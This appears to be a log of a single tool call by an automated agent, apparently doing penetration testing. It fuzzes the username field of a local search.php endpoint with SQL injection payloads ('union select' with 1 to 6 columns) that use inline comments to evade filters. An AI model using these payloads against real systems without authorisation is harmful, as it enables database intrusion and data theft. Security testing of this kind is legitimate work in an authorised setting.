# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"form":{"username":"{{params(p)}}"},"fuzztag":true,"max-requests":6,"method":"POST","url":"http://127.0.0.1:8080/search.php","variables":{"p":["x'/**/union/**/select/**/1","x'/**/union/**/select/**/1,2","x'/**/union/**/select/**/1,2,3","x'/**/union/**/select/**/1,2,3,4","x'/**/union/**/select/**/1,2,3,4,5","x'/**/union/**/select/**/1,2,3,4,5,6"]}},"identifier":"union_cols_bypass"}
```

